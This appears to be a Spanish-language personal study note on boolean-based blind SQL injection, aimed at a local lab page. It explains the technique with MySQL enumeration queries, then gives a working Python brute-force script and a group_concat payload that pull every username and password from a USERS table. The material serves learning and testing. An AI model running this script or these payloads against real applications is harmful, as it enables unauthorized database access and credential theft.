
---
- Tags: #OWASPTOP10 #SQLi #explotación #web #Vuln #database 
----

#### QUÉ ES?

La inyección SQL a ciegas (Blind SQL Injection) es un tipo de inyección SQL en la que la aplicación no muestra directamente los resultados de la consulta, pero aun así filtra la información de la base de datos a través del comportamiento de la pagina.

Generalmente podemos descubrir basandonoso en:

- Tiempo
- Condiciones

De hecho, dentro der las inyecciones SQL podemos encontrar 3 formas de hacer [[Blind SQLi]] 
#### BOOLEAN BASED

Podemos encontrar diferentes tipos de datos a través de condiciones booleanas, es decir a través de condiciones que nos devuelvan **TRUE o FALSE**. No podemos ver los datos en pantalla, pero, si podemos inferir información de la base de datos haciendo preguntas que la aplicación responde con **verdadero/falso**. 

**CÓMO FUNCIONA?**

1. La aplicación ejecuta una consulta SQL que incluye datos controlados por el usuario (por ejemplo, un parámetro user).

2. El atacante modifica ese parámetro para introducir una condición SQL cuya verdad depende de un dato de la base (por ejemplo: “¿el primer carácter del usuario es 'A'?”).

3. La página web mostrará dos tipos de respuestas perceptibles (aunque no devuelva datos): por ejemplo distinto contenido, distinto tamaño de respuesta, redirección, o la aparición/desaparición de un elemento en la página.

4. Observando la diferencia (true vs false), el atacante va recuperando los datos bit a bit o carácter a carácter.

**EJEMPLO**
![[Pasted image 20251001081204.png]]
Tenemos la siguiente tabla *scientist* con las siguientes columnas y datos...

```bash
select firstname from scientist where id=1
```

Partimos de la siguiente query... Esto en teoría nos arrojaría albert:
![[Pasted image 20251001081415.png]]

Ahora, cómo podemos empezar la enumeración? Como ya sabemos en un tipo de inyección a ciegas no podemos guiarnos por información mostrada, ya que no hay. Por tanto nos vamos a fijar en comportamiento dependiendo se una condición es **TRUE o FALSE**

![[Pasted image 20251001084012.png]]

Creamos una condición donde podemas comprobar que sea verdadera cierta condición... En el siguiente caso estamos comprobando que la primer letra de schema_name *(substring(schema_name,1,1))* sea 'a'. 

Si nos devuelve TRUE es cierto, sino nos devolvera FALSE... Así podriamos enumerar letra por letra el nombre de la base de datos. Ocupamos Limit 0,1 para que unicamente nos enfoquemos en la primer base de datos, en este caso "information_schema". 

```bash
select (select substring(schema_name,1,1) from information_schema.schemata limit 0,1)='a';
```

Nos devuelve "0"... Recordemos que 0=FALSE y 1=TRUE
![[Pasted image 20251001083539.png]]

Si intentamos con 'i' nos arroja 1, es decir verdadero..
![[Pasted image 20251001083906.png]]

La primer letra para la primer base de datos SÍ es 'i' por tanto nos arroja 1, si en la segunda letra igualaramos a 'n' nos arrojaría TRUE.

```bash
select (select substring(schema_name,2,1) from information_schema.schemata limit 0,1)='n';
```

![[Pasted image 20251001084845.png]]

Y así seguiríamos letra por letra...

##### SCRIPT SQLI BOOLEAN BASED

```python3
#!/usr/bin/env python3

import requests
import sys
import time
import string
import signal
from pwn import *


#CTRL + C
def ctrl_c(sig, frame):
    print (f"\n[!] Saliendo...")
    sys.exit(1)

signal.signal(signal.SIGINT, ctrl_c)


#VARIABLES GLOBALES

main_url = "http://localhost/sqli-blind.php"
decoded_info = ""

#FUNCIONES

def sqli():
    global decoded_info

    p1 = log.progress("Inyección SQL")
    p1.status("Iniciando Inyección:")

    time.sleep(2)

    p2 = log.progress("Datos extraidos")

    for position in range(1, 15):
        for character in range(33, 126):
            sqli_url = main_url + "?user=1 and (select (select ascii(substring(password,%d,1)) from USERS where id=1)=%d)" % (position, character)
            p1.status(sqli_url)

            r = requests.get(sqli_url)
            if r.status_code == 200:
                decoded_info += chr(character)
                p2.status(decoded_info)
                break

if __name__ == '__main__':

    sqli()
```

modificando el payload de sqli_url por...
```bash
"?user=1 and (select (select ascii(substring((select group_concat(username,0x3a,password) from USERS),%d,1))from USERS where id=1)=%d)" % (position, character)
```
Extraemos todos los usuarios y todas las constraseñas al mismo tiempo.


